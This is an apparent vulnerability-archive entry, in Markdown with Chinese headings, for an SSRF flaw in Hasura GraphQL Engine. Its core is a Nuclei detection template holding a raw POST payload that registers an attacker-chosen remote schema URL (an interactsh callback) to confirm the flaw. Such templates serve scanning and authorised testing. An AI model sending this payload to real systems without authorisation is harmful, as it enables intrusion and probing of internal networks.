---
title: 'hasura-graphql-ssrf: Hasura GraphQL Engine - Server Side Request Forgery'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Hasura GraphQL Engine
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hasura-graphql-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/F2qgks1UZ-0DlJLA4BvWhOSQtsEN2b90bMjmz5yJoKz3O4T6NW1u8pQhwgT_owEecoAKlf0kQ1mDaacYIjQHw8FBWZp_nUaoRjZSRcbLCxjDFxhKkODlcCOq
references:
- https://nvd.nist.gov/vuln/detail/CVE-2021-47715
- https://github.com/advisories/GHSA-8p9c-w6fc-vjgh
- https://pentest-tools.com/vulnerabilities-exploits/hasura-graphql-engine-server-side-request-forgery_28968
- https://www.exploit-db.com/exploits/49791
- https://www.vulncheck.com/advisories/hasura-graphql-server-side-request-forgery-via-remote-schema-injection
- https://www.invicti.com/web-application-vulnerabilities/hasura-graphql-api-without-authentication
---

# hasura-graphql-ssrf: Hasura GraphQL Engine - Server Side Request Forgery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/F2qgks1UZ-0DlJLA4BvWhOSQtsEN2b90bMjmz5yJoKz3O4T6NW1u8pQhwgT_owEecoAKlf0kQ1mDaacYIjQHw8FBWZp_nUaoRjZSRcbLCxjDFxhKkODlcCOq) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hasura GraphQL Engine
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Hasura GraphQL Engine is vulnerable to SSRF( Server Side Request Forgery )

## PoC

```yaml
id: hasura-graphql-ssrf

info:
  name: Hasura GraphQL Engine - Server Side Request Forgery
  author: princechaddha
  severity: high
  description: Hasura GraphQL Engine is vulnerable to SSRF( Server Side Request Forgery )
  reference:
    - https://cxsecurity.com/issue/WLB-2021040115
  classification:
    cwe-id: CWE-918
  metadata:
    max-request: 1
  tags: hasura,ssrf,graphql,vuln

http:
  - raw:
      - |
        POST /v1/query HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json
        Accept: */*

        {
           "type":"bulk",
           "args":[
              {
                 "type":"add_remote_schema",
                 "args":{
                    "name":"test",
                    "definition":{
                       "url":"https://{{interactsh-url}}",
                       "headers":[
                       ],
                       "timeout_seconds":60,
                       "forward_client_headers":true
                    }
                 }
              }
           ]
        }

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 400

      - type: word
        part: interactsh_protocol
        words:
          - "http"
# digest: 4a0a0047304502207c7885d45f9ca47defd68efb884c2c7aa5eeb644a7b90381d8af7e1025814037022100e59fb92710c675b1f705552a905e48c1bc5a44e7f54e5302b74be3d7cf3ef86d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hasura-graphql-ssrf-hasura-graphql-engine-server-side-request-forgery.yaml`](../../pocs/2025/2025_hasura-graphql-ssrf-hasura-graphql-engine-server-side-request-forgery.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hasura-graphql-ssrf.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2021-47715
- https://github.com/advisories/GHSA-8p9c-w6fc-vjgh
- https://pentest-tools.com/vulnerabilities-exploits/hasura-graphql-engine-server-side-request-forgery_28968
- https://www.exploit-db.com/exploits/49791
- https://www.vulncheck.com/advisories/hasura-graphql-server-side-request-forgery-via-remote-schema-injection
- https://www.invicti.com/web-application-vulnerabilities/hasura-graphql-api-without-authentication
